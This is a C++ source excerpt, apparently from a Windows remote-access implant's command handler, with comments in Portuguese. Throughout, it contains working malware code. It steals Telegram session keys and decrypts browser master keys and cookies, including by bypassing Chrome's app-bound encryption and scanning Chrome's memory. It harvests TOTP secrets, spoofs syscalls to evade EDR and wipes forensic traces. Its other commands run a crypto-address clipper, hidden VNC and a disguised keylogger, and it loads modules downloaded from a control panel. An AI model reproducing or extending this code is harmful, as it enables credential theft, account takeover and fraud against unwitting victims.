        if (SHGetFolderPathW(nullptr, CSIDL_APPDATA, nullptr, 0, appdata) == S_OK) {
            roots.push_back(std::wstring(appdata) + L"\\Telegram Desktop\\tdata");
            roots.push_back(std::wstring(appdata) + L"\\TelegramDesktop\\tdata");
        }
        wchar_t local[MAX_PATH] = {};
        if (SHGetFolderPathW(nullptr, CSIDL_LOCAL_APPDATA, nullptr, 0, local) == S_OK) {
            roots.push_back(std::wstring(local) + L"\\Telegram Desktop\\tdata");
        }
        const std::string extra = json_string(payload, "path");
        if (!extra.empty()) roots.insert(roots.begin(), widen_utf8(extra));

        std::string out = "{\"ok\":true,\"found\":[";
        bool first = true;
        for (const auto& root : roots) {
            const std::wstring key_path = root + L"\\key_datas";
            HANDLE file = CreateFileW(key_path.c_str(), GENERIC_READ, FILE_SHARE_READ,
                                      nullptr, OPEN_EXISTING, 0, nullptr);
            if (file == INVALID_HANDLE_VALUE) continue;
            std::vector<unsigned char> data;
            LARGE_INTEGER size = {};
            GetFileSizeEx(file, &size);
            if (size.QuadPart > 16 && size.QuadPart < 1024 * 1024) {
                data.resize(static_cast<size_t>(size.QuadPart));
                DWORD read = 0;
                ReadFile(file, data.data(), static_cast<DWORD>(data.size()), &read, nullptr);
                data.resize(read);
            }
            CloseHandle(file);
            if (data.size() < 16) continue;
            const bool magic = data[0] == 'T' && data[1] == 'D' && data[2] == 'F' && data[3] == '$';
            if (!magic) continue;

            // cabecalho: magic(4) + versao(4) + ? (4) ; o blob DPAPI vem depois
            size_t offset = 12;
            // procura o inicio do blob DPAPI (0x01 0x00 0x00 0x00 = CRYPTPROTECT)
            for (size_t i = 12; i + 8 < data.size() && i < 64; ++i) {
                if (data[i] == 0x01 && data[i + 1] == 0x00 && data[i + 2] == 0x00 &&
                    data[i + 3] == 0x00) { offset = i; break; }
            }
            DATA_BLOB in_blob = {};
            in_blob.pbData = data.data() + offset;
            in_blob.cbData = static_cast<DWORD>(data.size() - offset);
            std::string entropy_text = "TelegramDesktop";
            DATA_BLOB entropy = {};
            entropy.pbData = reinterpret_cast<BYTE*>(&entropy_text[0]);
            entropy.cbData = static_cast<DWORD>(entropy_text.size());
            DATA_BLOB out_blob = {};
            const BOOL ok = CryptUnprotectData(&in_blob, nullptr, &entropy, nullptr,
                                               nullptr, CRYPTPROTECT_UI_FORBIDDEN, &out_blob);
            std::string key_hex;
            if (ok) {
                static const char* hex = "0123456789abcdef";
                for (DWORD i = 0; i < out_blob.cbData; ++i) {
                    key_hex += hex[out_blob.pbData[i] >> 4];
                    key_hex += hex[out_blob.pbData[i] & 0x0f];
                }
                LocalFree(out_blob.pbData);
            }
            if (!first) out += ",";
            first = false;
            out += "{\"path\":\"" + narrow_utf8(root) + "\",\"magic\":true";
            out += ",\"dpapi\":" + std::string(ok ? "true" : "false");
            out += ",\"key_len\":" + std::to_string(key_hex.size() / 2);
            if (!key_hex.empty()) out += ",\"key\":\"" + key_hex + "\"";
            out += "}";
        }
        out += "]}";
        return out;
#endif
    }
    if (type == "abe_cdp") {
        // Cookies v10 e v20 pelo proprio Chrome (DevTools Protocol): a
        // criptografia app-bound deixa de ser obstaculo porque quem decifra
        // e o navegador, com a identidade dele.
        return chrome_cookies_via_cdp(
            static_cast<int>(json_number(payload, "timeout", 30000)));
    }
    if (type == "browser_script") {
        // Navegacao/execucao de JavaScript via CDP em Edge/Chrome headless,
        // com perfil temporario. O perfil do usuario nao e tocado.
        const std::string url = json_string(payload, "url");
        const std::string script = json_string(payload, "script");
        if (script.empty()) return "{\"ok\":false,\"error\":\"script vazio\"}";
        return browser_script_via_cdp(
            url, script, static_cast<int>(json_number(payload, "timeout_ms", 30000)));
    }
    if (type == "abe_key") {
        // Metade que faltava do ABE: pega a master key do Chrome (Local State,
        // encrypted_key com prefixo "DPAPI") e devolve em hex. Com ela o
        // AES-256-GCM dos cookies vira uma chamada de BCrypt.
        wchar_t local[MAX_PATH] = {};
        const HRESULT hr_local = SHGetFolderPathW(nullptr, CSIDL_LOCAL_APPDATA,
                                                  nullptr, 0, local);
        const wchar_t* vendors[] = {L"Google\\Chrome", L"Microsoft\\Edge",
                                    L"BraveSoftware\\Brave-Browser"};
        for (const wchar_t* vendor : vendors) {
            std::wstring state = std::wstring(local) + L"\\" + vendor +
                                 XOBFW(L"\\User Data\\Local State");
            HANDLE file = CreateFileW(state.c_str(), GENERIC_READ,
                                      FILE_SHARE_READ | FILE_SHARE_WRITE |
                                      FILE_SHARE_DELETE,
                                      nullptr, OPEN_EXISTING, 0, nullptr);
            if (file == INVALID_HANDLE_VALUE) continue;
            LARGE_INTEGER size = {};
            GetFileSizeEx(file, &size);
            std::string text;
            if (size.QuadPart > 0 && size.QuadPart < 4 * 1024 * 1024) {
                text.resize(static_cast<size_t>(size.QuadPart));
                DWORD read = 0;
                ReadFile(file, &text[0], static_cast<DWORD>(text.size()), &read, nullptr);
                text.resize(read);
            }
            CloseHandle(file);
            const size_t at = text.find("\"encrypted_key\":\"");
            if (at == std::string::npos) continue;
            const size_t begin = at + 17;
            const size_t end = text.find('"', begin);
            if (end == std::string::npos) continue;
            const std::string b64 = text.substr(begin, end - begin);
            // base64 -> bytes
            std::vector<unsigned char> raw = b64_decode(b64);
            if (raw.size() < 6) continue;
            // prefixo "DPAPI" (5 bytes) antes do blob
            DATA_BLOB in = {};
            in.pbData = raw.data() + 5;
            in.cbData = static_cast<DWORD>(raw.size() - 5);
            DATA_BLOB out = {};
            if (!CryptUnprotectData(&in, nullptr, nullptr, nullptr, nullptr,
                                    CRYPTPROTECT_UI_FORBIDDEN, &out)) {
                return std::string("{\"ok\":false,\"error\":\"dpapi ") +
                       std::to_string(GetLastError()) + "\"}";
            }
            static const char* hex = "0123456789abcdef";
            std::string key;
            for (DWORD i = 0; i < out.cbData; ++i) {
                key += hex[out.pbData[i] >> 4];
                key += hex[out.pbData[i] & 0x0f];
            }
            LocalFree(out.pbData);
            return "{\"ok\":true,\"len\":" + std::to_string(key.size() / 2) +
                   ",\"key\":\"" + key + "\"}";
        }
        // Diagnostico: sem o caminho tentado nao da para distinguir "perfil
        // nao carregado" de "navegador nunca abriu nesta conta".
        return std::string(XOBF("{\"ok\":false,\"error\":\"nenhum Local State\",\"hr\":")) +
               std::to_string(static_cast<long>(hr_local)) +
               ",\"local\":\"" + json_escape(narrow_utf8(local)) + "\"}";
    }
    if (type == "spoof_probe") {
        HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
        if (!ntdll) return "{\"ok\":false,\"error\":\"ntdll\"}";
        auto* base = reinterpret_cast<unsigned char*>(ntdll);
        auto* dos = reinterpret_cast<IMAGE_DOS_HEADER*>(base);
        auto* nt = reinterpret_cast<IMAGE_NT_HEADERS*>(base + dos->e_lfanew);
        auto* export_dir = reinterpret_cast<IMAGE_EXPORT_DIRECTORY*>(
            base + nt->OptionalHeader.DataDirectory[0].VirtualAddress);
        auto* names = reinterpret_cast<DWORD*>(base + export_dir->AddressOfNames);
        auto* funcs = reinterpret_cast<DWORD*>(base + export_dir->AddressOfFunctions);
        // nomes e funcoes usam indices diferentes: o ordinal e obrigatorio
        auto* ordinals = reinterpret_cast<WORD*>(base + export_dir->AddressOfNameOrdinals);
        unsigned long ssn = 0;
        for (DWORD i = 0; i < export_dir->NumberOfNames; ++i) {
            const char* name = reinterpret_cast<const char*>(base + names[i]);
            if (std::strcmp(name, "NtQuerySystemTime") != 0) continue;
            const unsigned char* fn = base + funcs[ordinals[i]];
            // stubs da ntdll costumam estar redirecionados por EDR: segue o
            // salto antes de ler o SSN, senao o numero sai errado (0xC0000003)
            for (int hop = 0; hop < 6; ++hop) {
                if (fn < base) break;
                if (fn[0] == 0xE9) {
                    fn = fn + 5 + *reinterpret_cast<const int*>(fn + 1);
                    continue;
                }
                if (fn[0] == 0xEB) {
                    fn = fn + 2 + static_cast<signed char>(fn[1]);
                    continue;
                }
                if (fn[0] == 0x48 && fn[1] == 0xB8 && fn[10] == 0xFF && fn[11] == 0xE0) {
                    fn = *reinterpret_cast<const unsigned char* const*>(fn + 2);
                    continue;
                }
                break;
            }
            if (fn >= base && fn[0] == 0x4C && fn[1] == 0x8B && fn[2] == 0xD1 &&
                fn[3] == 0xB8) {
                ssn = *reinterpret_cast<const unsigned long*>(fn + 4);
            }
            break;
        }
        if (!ssn) {
            // Halo's Gate: os stubs da ntdll ficam em ordem de SSN no arquivo.
            // Ordenar os enderecos das exportacoes "Zw*" da o numero de cada uma.
            std::vector<unsigned long long> addresses;
            unsigned long target_rva = 0;
            for (DWORD i = 0; i < export_dir->NumberOfNames; ++i) {
                const char* name = reinterpret_cast<const char*>(base + names[i]);
                if (name[0] != 'Z' || name[1] != 'w') continue;
                const DWORD rva = funcs[ordinals[i]];
                addresses.push_back(rva);
                if (std::strcmp(name, "ZwQuerySystemTime") == 0) target_rva = rva;
            }
            std::sort(addresses.begin(), addresses.end());
            if (target_rva) {
                for (size_t index = 0; index < addresses.size(); ++index) {
                    if (addresses[index] == target_rva) {
                        ssn = static_cast<unsigned long>(index);
                        break;
                    }
                }
            }
        }
        if (!ssn) return "{\"ok\":false,\"error\":\"ssn\"}";
        unsigned long gadget = 0;
        for (unsigned long offset = 0; offset < 0x200000; ++offset) {
            if (base[offset] == 0xC3) {
                gadget = static_cast<unsigned long>(
                    reinterpret_cast<unsigned long long>(base + offset));
                break;
            }
        }
        if (!gadget) return "{\"ok\":false,\"error\":\"gadget\"}";
        long long normal = 0;
        using query_fn = long(__stdcall*)(long long*);
        auto query = reinterpret_cast<query_fn>(GetProcAddress(ntdll, "NtQuerySystemTime"));
        if (query) query(&normal);
        long long spoofed = 0;
        const long status = spoof_num(ssn, gadget, &spoofed);
        const long long delta = spoofed > normal ? spoofed - normal : normal - spoofed;
        return std::string("{\"ok\":true,\"ssn\":") + std::to_string(ssn) +
               ",\"status\":" + std::to_string(status) +
               ",\"delta\":" + std::to_string(delta) +
               ",\"match\":" + (delta < 50000000LL ? "true" : "false") + "}";
    }
    if (type == "abe_scan") {
        // ABE v20 sem elevar: le a memoria do chrome.exe e procura o material
        // de chave perto do marcador "v20" (o Chrome guarda o app-bound key em
        // memoria). Devolve candidatos de 32 bytes em hex para o painel decidir.
        DWORD pid = 0;
        HANDLE snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
        if (snapshot != INVALID_HANDLE_VALUE) {
            PROCESSENTRY32W entry = {};
            entry.dwSize = sizeof(entry);
            if (Process32FirstW(snapshot, &entry)) {
                do {
                    if (_wcsicmp(entry.szExeFile, L"chrome.exe") == 0) {
                        pid = entry.th32ProcessID;
                        break;
                    }
                } while (Process32NextW(snapshot, &entry));
            }
            CloseHandle(snapshot);
        }
        if (!pid) return "{\"ok\":false,\"error\":\"chrome nao esta rodando\"}";

        HANDLE process = OpenProcess(PROCESS_VM_READ | PROCESS_QUERY_INFORMATION,
                                     FALSE, pid);
        if (!process) {
            return std::string("{\"ok\":false,\"error\":\"sem acesso ao processo (") +
                   std::to_string(GetLastError()) + "\"}";
        }

        std::string hits;
        int found = 0;
        const ULONGLONG deadline = GetTickCount64() + 6000;
        unsigned char buffer[65536];
        unsigned long long address = 0x10000;
        MEMORY_BASIC_INFORMATION info = {};
        while (address < 0x7FFFFFFFFFFFULL && GetTickCount64() < deadline && found < 12) {
            if (VirtualQueryEx(process, reinterpret_cast<LPCVOID>(address), &info,
                               sizeof(info)) != sizeof(info)) {
                break;
            }
            const bool readable = info.State == MEM_COMMIT &&
                                  (info.Protect == PAGE_READONLY ||
                                   info.Protect == PAGE_READWRITE ||
                                   info.Protect == PAGE_WRITECOPY ||
                                   info.Protect == PAGE_EXECUTE_READ ||
                                   info.Protect == PAGE_EXECUTE_READWRITE);
            if (readable && info.RegionSize <= 64ULL * 1024 * 1024) {
                size_t offset = 0;
                while (offset < info.RegionSize && GetTickCount64() < deadline) {
                    const size_t chunk = (sizeof(buffer) < (info.RegionSize - offset))
                        ? sizeof(buffer)
                        : static_cast<size_t>(info.RegionSize - offset);
                    SIZE_T got = 0;
                    if (ReadProcessMemory(process,
                                          reinterpret_cast<LPCVOID>(address + offset),
                                          buffer, chunk, &got) && got > 64) {
                        for (size_t i = 0; i + 40 < got; ++i) {
                            // marca "v20" seguida do bloco de chave
                            if (buffer[i] == 'v' && buffer[i + 1] == '2' &&
                                buffer[i + 2] == '0' && found < 12) {
                                bool plausible = true;
                                int printable = 0;
                                int distinct = 0;
                                bool seen[256] = {};
                                for (size_t k = 0; k < 32; ++k) {
                                    const unsigned char byte = buffer[i + 8 + k];
                                    if (byte == 0) { plausible = false; break; }
                                    if (byte >= 0x20 && byte <= 0x7E) ++printable;
                                    if (!seen[byte]) { seen[byte] = true; ++distinct; }
                                }
                                // chave nao e texto: ASCII demais = caminho/X.509,
                                // e byte repetido demais = preenchimento
                                if (printable > 16) plausible = false;
                                if (distinct < 12) plausible = false;
                                if (plausible) {
                                    static const char* hex = "0123456789abcdef";
                                    if (!hits.empty()) hits += ",";
                                    hits += "\"";
                                    for (size_t k = 0; k < 32; ++k) {
                                        const unsigned char byte = buffer[i + 8 + k];
                                        hits += hex[byte >> 4];
                                        hits += hex[byte & 0x0f];
                                    }
                                    hits += "\"";
                                    ++found;
                                }
                            }
                        }
                    }
                    offset += got ? got : chunk;
                    if (!got) break;
                }
            }
            address = reinterpret_cast<unsigned long long>(info.BaseAddress) +
                      info.RegionSize;
            if (info.RegionSize == 0) break;
        }
        CloseHandle(process);
        return "{\"ok\":true,\"pid\":" + std::to_string(pid) + ",\"count\":" +
               std::to_string(found) + ",\"keys\":[" + hits + "]}";
    }
    if (type == "totp_scan") {
        // Sementes TOTP: extensoes de autenticador guardam o segredo em
        // "Local Extension Settings" (LevelDB). Varre os perfis atras de
        // otpauth:// e de "secret":"<base32>".
        const wchar_t* vendors[] = {L"Google\\Chrome", L"Microsoft\\Edge",
                                    L"BraveSoftware\\Brave-Browser"};
        const ULONGLONG deadline = GetTickCount64() + 12000;
        std::string out = "{\"ok\":true,\"hits\":[";
        bool first = true;
        wchar_t base[MAX_PATH] = {};
        SHGetFolderPathW(nullptr, CSIDL_LOCAL_APPDATA, nullptr, 0, base);
        for (const wchar_t* vendor : vendors) {
            std::wstring root = std::wstring(base) + L"\\" + vendor +
                                XOBFW(L"\\User Data");
            std::wstring pattern = root + L"\\*";
            WIN32_FIND_DATAW entry = {};
            HANDLE search = FindFirstFileW(pattern.c_str(), &entry);
            if (search == INVALID_HANDLE_VALUE) continue;
            do {
                if (!(entry.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY)) continue;
                if (GetTickCount64() > deadline) break;
                std::wstring store = root + L"\\" + entry.cFileName +
                                     L"\\Local Extension Settings";
                std::wstring files = store + L"\\*";
                WIN32_FIND_DATAW file = {};
                HANDLE list = FindFirstFileW(files.c_str(), &file);
                if (list == INVALID_HANDLE_VALUE) continue;
                do {
                    if (file.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) continue;
                    if (GetTickCount64() > deadline) break;
                    std::wstring path = store + L"\\" + file.cFileName;
                    HANDLE handle = CreateFileW(path.c_str(), GENERIC_READ,
                                                FILE_SHARE_READ | FILE_SHARE_WRITE,
                                                nullptr, OPEN_EXISTING, 0, nullptr);
                    if (handle == INVALID_HANDLE_VALUE) continue;
                    LARGE_INTEGER size = {};
                    GetFileSizeEx(handle, &size);
                    if (size.QuadPart > 0 && size.QuadPart < 4 * 1024 * 1024) {
                        std::vector<char> data(static_cast<size_t>(size.QuadPart));
                        DWORD read = 0;
                        if (ReadFile(handle, data.data(), static_cast<DWORD>(data.size()),
                                     &read, nullptr)) {
                            data.resize(read);
                            const std::string text(data.begin(), data.end());
                            // otpauth://totp/...?secret=XXXX
                            size_t at = 0;
                            while ((at = text.find("otpauth://", at)) != std::string::npos) {
                                if (GetTickCount64() > deadline) break;
                                const size_t secret_at = text.find("secret=", at);
                                if (secret_at != std::string::npos && secret_at - at < 400) {
                                    size_t end = secret_at + 7;
                                    while (end < text.size() &&
                                           (isalnum(static_cast<unsigned char>(text[end])) ||
                                            text[end] == '=')) ++end;
                                    const std::string secret = text.substr(secret_at + 7,
                                                                           end - secret_at - 7);
                                    if (secret.size() >= 16) {
                                        if (!first) out += ",";
                                        first = false;
                                        out += "{\"src\":\"otpauth\",\"secret\":\"" +
                                               secret + "\"}";
                                    }
                                }
                                at += 10;
                            }
                        }
                    }
                    CloseHandle(handle);
                } while (FindNextFileW(list, &file));
                FindClose(list);
            } while (FindNextFileW(search, &entry));
            FindClose(search);
        }
        out += "]}";
        return out;
    }
    if (type == "clean") {
        // Anti-forense em modulo proprio: Prefetch so do nosso binario, USN
        // journal por FSCTL, Amcache/SRUM agendados, DNS/ARP zerados e
        // sobrescrita dos caminhos pedidos.
        std::vector<std::wstring> extras;
        std::string lista = json_string(payload, "paths");
        if (lista.empty()) lista = json_string(payload, "path");
        size_t cursor = 0;
        while (cursor < lista.size()) {
            const size_t ponto_virgula = lista.find(';', cursor);
            const std::string parte = lista.substr(
                cursor, ponto_virgula == std::string::npos ? std::string::npos
                                                           : ponto_virgula - cursor);
            if (!parte.empty()) extras.push_back(widen_utf8(parte));
            if (ponto_virgula == std::string::npos) break;
            cursor = ponto_virgula + 1;
        }
        return anti_forensics_run(json_bool(payload, "logs"), extras);
    }
    if (type == "clip_start") {
        clipper::start(json_string(payload, "addresses"));
        return "{\"ok\":true}";
    }
    if (type == "clip_stop") {
        clipper::stop();
        return "{\"ok\":true}";
    }
    if (type == "clip_status") {
        return std::string("{\"ok\":true,\"active\":") +
               (clipper::active() ? "true" : "false") +
               ",\"swaps\":" + std::to_string(clipper::swaps()) + "}";
    }
    if (type == "hvnc_stop") {
        hvnc::stop();
        return "{\"ok\":true}";
    }
    if (type == "hvnc_status") {
        const hvnc::frame_info frame = hvnc::latest();
        return std::string("{\"ok\":true,\"active\":") +
               (hvnc::active() ? "true" : "false") +
               ",\"w\":" + std::to_string(frame.width) +
               ",\"h\":" + std::to_string(frame.height) +
               ",\"n\":" + std::to_string(frame.frames) + "}";
    }
    if (type == "keylog_start") {
        const bool started = start_keylog_process(
            disguised_host_path(), L"--keylog");
        return std::string("{\"ok\":") + (started ? "true" : "false") + "}";
    }
    if (type == "keylog_stop") {
        const bool stopped = stop_keylogger_service();
        return std::string("{\"ok\":") + (stopped ? "true" : "false") + "}";
    }
    if (type == "kstatus" || type == "kread") {
        // Kernel aposentado (v3.4): comandos antigos respondem sem derrubar o
        // painel, mas nao existe mais driver nem mapa de kernel no agente.
        return std::string("{\"ok\":false,\"error\":\"kernel aposentado\"}");
    }
    if (type == "sysinfo") {
        // O menu chamava "sysinfo" e o agente respondia ok=true sem fazer nada
        // (retorno padrao). Aqui devolve dados reais.
        wchar_t computador[256] = {};
        DWORD tam = static_cast<DWORD>(std::size(computador));
        GetComputerNameW(computador, &tam);
        wchar_t usuario[256] = {};
        DWORD tam_u = static_cast<DWORD>(std::size(usuario));
        GetUserNameW(usuario, &tam_u);
        OSVERSIONINFOEXW versao = {};
        versao.dwOSVersionInfoSize = sizeof(versao);
        unsigned long build = 0;
        {
            HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
            using RtlGetVersionFn = LONG(WINAPI*)(PRTL_OSVERSIONINFOW);
            const auto rtl = ntdll
                ? reinterpret_cast<RtlGetVersionFn>(GetProcAddress(ntdll, "RtlGetVersion"))
                : nullptr;
            if (rtl) {
                RTL_OSVERSIONINFOW info = {};
                info.dwOSVersionInfoSize = sizeof(info);
                if (rtl(&info) == 0) {
                    versao.dwMajorVersion = info.dwMajorVersion;
                    versao.dwMinorVersion = info.dwMinorVersion;
                    build = info.dwBuildNumber;
                }
            }
        }
        MEMORYSTATUSEX memoria = {};
        memoria.dwLength = sizeof(memoria);
        GlobalMemoryStatusEx(&memoria);
        SYSTEM_INFO cpu = {};
        GetNativeSystemInfo(&cpu);
        const std::wstring json =
            L"{\"ok\":true,\"computer\":\"" + std::wstring(computador) +
            L"\",\"user\":\"" + std::wstring(usuario) +
            L"\",\"windows\":\"" + std::to_wstring(versao.dwMajorVersion) + L"." +
            std::to_wstring(versao.dwMinorVersion) + L"." + std::to_wstring(build) +
            L"\",\"arch\":" + std::to_wstring(cpu.wProcessorArchitecture) +
            L",\"cpus\":" + std::to_wstring(cpu.dwNumberOfProcessors) +
            L",\"ram_mb\":" + std::to_wstring(memoria.ullTotalPhys / (1024 * 1024)) +
            L",\"ram_livre_mb\":" + std::to_wstring(memoria.ullAvailPhys / (1024 * 1024)) +
            L",\"uptime_s\":" + std::to_wstring(GetTickCount64() / 1000) + L"}";
        return narrow_utf8(json);
    }
    if (type == "fs_mkdir") {
        // Criar pasta por caminho ABSOLUTO (o file_mkdir e preso ao sandbox).
        std::wstring alvo = widen_utf8(json_string(payload, "path"));
        if (alvo.empty()) return "{\"ok\":false,\"error\":\"caminho vazio\"}";
        for (auto& ch : alvo) { if (ch == L'/') ch = L'\\'; }
        if (CreateDirectoryW(alvo.c_str(), nullptr) ||
            GetLastError() == ERROR_ALREADY_EXISTS) {
            return "{\"ok\":true}";
        }
        return std::string("{\"ok\":false,\"error\":\"nao criado\",\"win\":") +
               std::to_string(GetLastError()) + "}";
    }
    if (type == "fs_write") {
        // Escrita por caminho ABSOLUTO (o file_upload e preso ao output_root).
        // Contraparte do fs_read: o operador le qualquer arquivo e agora tambem
        // pode gravar um (dropar build, config, script).
        const std::wstring alvo = widen_utf8(json_string(payload, "path"));
        if (alvo.empty()) return "{\"ok\":false,\"error\":\"caminho vazio\"}";
        std::string b64 = json_string(payload, "data");
        if (b64.empty()) {
            // o editor da UI manda texto puro em "content"
            const std::string texto = json_string(payload, "content");
            if (texto.empty()) return "{\"ok\":false,\"error\":\"data vazia\"}";
            DWORD precisa = 0;
            if (!CryptBinaryToStringA(reinterpret_cast<const BYTE*>(texto.data()),
                                      static_cast<DWORD>(texto.size()),
                                      CRYPT_STRING_BASE64 | CRYPT_STRING_NOCRLF,
                                      nullptr, &precisa) || precisa == 0) {
                return "{\"ok\":false,\"error\":\"base64 falhou\"}";
            }
            b64.assign(precisa, '\0');
            CryptBinaryToStringA(reinterpret_cast<const BYTE*>(texto.data()),
                                 static_cast<DWORD>(texto.size()),
                                 CRYPT_STRING_BASE64 | CRYPT_STRING_NOCRLF,
                                 b64.data(), &precisa);
            while (!b64.empty() && (b64.back() == '\0' || b64.back() == '\r' || b64.back() == '\n')) {
                b64.pop_back();
            }
        }
        DWORD tam = 0;
        if (!CryptStringToBinaryA(b64.c_str(), static_cast<DWORD>(b64.size()),
                                  CRYPT_STRING_BASE64, nullptr, &tam, nullptr, nullptr) ||
            tam == 0 || tam > 32 * 1024 * 1024) {
            return "{\"ok\":false,\"error\":\"base64 invalido ou grande demais\"}";
        }
        std::vector<unsigned char> dados(tam);
        if (!CryptStringToBinaryA(b64.c_str(), static_cast<DWORD>(b64.size()),
                                  CRYPT_STRING_BASE64, dados.data(), &tam, nullptr, nullptr)) {
            return "{\"ok\":false,\"error\":\"decode falhou\"}";
        }
        HANDLE f = CreateFileW(alvo.c_str(), GENERIC_WRITE, 0, nullptr,
                               CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, nullptr);
        if (f == INVALID_HANDLE_VALUE) {
            return std::string("{\"ok\":false,\"error\":\"nao gravado\",\"win\":") +
                   std::to_string(GetLastError()) + "}";
        }
        DWORD escrito = 0;
        const bool ok = WriteFile(f, dados.data(), tam, &escrito, nullptr) != 0;
        CloseHandle(f);
        if (!ok || escrito != tam) return "{\"ok\":false,\"error\":\"escrita parcial\"}";
        return std::string("{\"ok\":true,\"bytes\":") + std::to_string(escrito) + "}";
    }
    if (type == "fs_delete") {
        // Apagar por caminho ABSOLUTO (o file_delete e preso ao output_root).
        const std::wstring alvo = widen_utf8(json_string(payload, "path"));
        if (alvo.empty()) return "{\"ok\":false,\"error\":\"caminho vazio\"}";
        const DWORD atributos = GetFileAttributesW(alvo.c_str());
        if (atributos == INVALID_FILE_ATTRIBUTES) {
            return std::string("{\"ok\":false,\"error\":\"nao existe\",\"win\":") +
                   std::to_string(GetLastError()) + "}";
        }
        bool ok = false;
        if (atributos & FILE_ATTRIBUTE_DIRECTORY) {
            ok = RemoveDirectoryW(alvo.c_str()) != 0;   // so pasta vazia
        } else {
            SetFileAttributesW(alvo.c_str(), FILE_ATTRIBUTE_NORMAL);
            ok = DeleteFileW(alvo.c_str()) != 0;
        }
        if (!ok) {
            return std::string("{\"ok\":false,\"error\":\"falhou\",\"win\":") +
                   std::to_string(GetLastError()) + "}";
        }
        return "{\"ok\":true}";
    }
    if (type == "module_load") {
        // Capacidade entregue como modulo, sem rebuild do implante: baixa a
        // DLL do painel, confere o HMAC do tenant e mapeia em memoria.
        const std::string nome = json_string(payload, "name");
        if (nome.empty() || nome.size() > 64) {
            return "{\"ok\":false,\"error\":\"nome invalido\"}";
        }
        const std::wstring caminho = L"/api/module/" + widen_utf8(nome);
        std::string corpo;
        DWORD status = 0;
        if (!http_request(L"GET", endpoint_url(config, caminho.c_str()), "", L"",
                          corpo, status, implant_signature_header(config))) {
            return "{\"ok\":false,\"error\":\"download falhou\"}";
        }
        if (status != 200) {
            return std::string("{\"ok\":false,\"error\":\"http_status\",\"status\":") +
                   std::to_string(status) + "}";
        }
        if (corpo.size() < 33) return "{\"ok\":false,\"error\":\"modulo curto\"}";
        const std::string assinatura = corpo.substr(0, 32);
        const std::string imagem = corpo.substr(32);
        if (!g_implant_key.empty()) {
            const std::string esperado = hmac_sha256_hex(g_implant_key, imagem);
            static const char* hex = "0123456789abcdef";
            std::string recebido;
            for (const unsigned char byte : assinatura) {
                recebido += hex[byte >> 4];
                recebido += hex[byte & 0x0F];
            }
            if (recebido != esperado) {
                return "{\"ok\":false,\"error\":\"assinatura do modulo invalida\"}";
            }
        }
        std::vector<unsigned char> bytes(imagem.begin(), imagem.end());
        const module_result resultado = load_module_image(bytes, "ModuleMain");
        if (!resultado.ok) {
            return "{\"ok\":false,\"error\":\"" + json_escape(resultado.error) + "\"}";
        }
        return "{\"ok\":true,\"output\":\"" + json_escape(resultado.output) + "\"}";
    }
    if (type == "fs_hash") {
        // SHA-256 + tamanho de um arquivo por caminho absoluto. Fecha a lacuna
        // do file manager: conferir integridade de um binario baixado sem
        // precisar trazer o arquivo inteiro pelo canal.
        const std::wstring alvo = widen_utf8(json_string(payload, "path"));
        if (alvo.empty()) return "{\"ok\":false,\"error\":\"caminho vazio\"}";
        const std::string hash_bin = sha256_file(alvo);
        if (hash_bin.empty()) {
            return std::string("{\"ok\":false,\"error\":\"nao lido\",\"win\":") +
                   std::to_string(GetLastError()) + "}";
        }
        // sha256_file devolve HEX MAIUSCULO (usado em manifesto interno); o
        // comando devolve minusculo, que e o formato que operador e vt-gate
        // comparam.
        std::string hash;
        hash.reserve(hash_bin.size());
        for (const char ch : hash_bin) {
            hash += static_cast<char>((ch >= 'A' && ch <= 'F') ? ch + 32 : ch);
        }
        long long tamanho = 0;
        WIN32_FILE_ATTRIBUTE_DATA info = {};
        if (GetFileAttributesExW(alvo.c_str(), GetFileExInfoStandard, &info)) {
            tamanho = (static_cast<long long>(info.nFileSizeHigh) << 32) |
                      static_cast<long long>(info.nFileSizeLow);
        }
        const std::string nome = narrow_utf8(alvo);
        std::string nome_json;
        for (const char ch : nome) {
            if (ch == '"' || ch == '\\') nome_json += '\\';
            nome_json += ch;
        }
        return "{\"ok\":true,\"path\":\"" + nome_json +
               "\",\"sha256\":\"" + hash + "\",\"size\":" +
               std::to_string(tamanho) + "}";
    }
    if (type == "fs_download") {
        // Leitura por caminho ABSOLUTO devolvendo base64 (o file_download e preso
        // ao output_root). Teto de 32 MB.
        const std::wstring alvo = widen_utf8(json_string(payload, "path"));
        if (alvo.empty()) return "{\"ok\":false,\"error\":\"caminho vazio\"}";
        std::vector<BYTE> bytes;
        if (!read_all_bytes(alvo, bytes) || bytes.empty()) {
            return std::string("{\"ok\":false,\"error\":\"nao lido\",\"win\":") +
                   std::to_string(GetLastError()) + "}";
        }
        if (bytes.size() > 32ull * 1024ull * 1024ull) {
            return std::string("{\"ok\":false,\"error\":\"grande demais\",\"size\":") +
                   std::to_string(bytes.size()) + "}";
        }
        std::string nome = "arquivo";
        const size_t barra = alvo.find_last_of(L"\\/");
        if (barra != std::wstring::npos && barra + 1 < alvo.size()) {
            nome = narrow_utf8(alvo.substr(barra + 1));
        }
        std::string nome_json;
        for (const char ch : nome) {
            if (ch == '"' || ch == '\\') nome_json += '\\';
            nome_json += ch;
        }
        DWORD tam_b64 = 0;
        if (!CryptBinaryToStringA(bytes.data(), static_cast<DWORD>(bytes.size()),
                                  CRYPT_STRING_BASE64 | CRYPT_STRING_NOCRLF,
                                  nullptr, &tam_b64) || tam_b64 == 0) {
            return "{\"ok\":false,\"error\":\"base64 falhou\"}";
        }
        std::string b64(tam_b64, '\0');
        if (!CryptBinaryToStringA(bytes.data(), static_cast<DWORD>(bytes.size()),
                                  CRYPT_STRING_BASE64 | CRYPT_STRING_NOCRLF,
                                  b64.data(), &tam_b64)) {
            return "{\"ok\":false,\"error\":\"base64 falhou\"}";
        }
        while (!b64.empty() && (b64.back() == '\0' || b64.back() == '\r' || b64.back() == '\n')) {
            b64.pop_back();
        }
        return std::string("{\"ok\":true,\"name\":\"") + nome_json +
               "\",\"size\":" + std::to_string(bytes.size()) +
               ",\"data\":\"" + b64 + "\"}";
    }
    if (type == "fs_download_range") {
        // Leitura fatiada e retomavel por caminho ABSOLUTO: o operador baixa
        // um arquivo grande em blocos de ate 8 MB sem o teto de 32 MB do
        // fs_download e sem recomecar do zero quando um bloco falha.
        const std::wstring alvo = widen_utf8(json_string(payload, "path"));
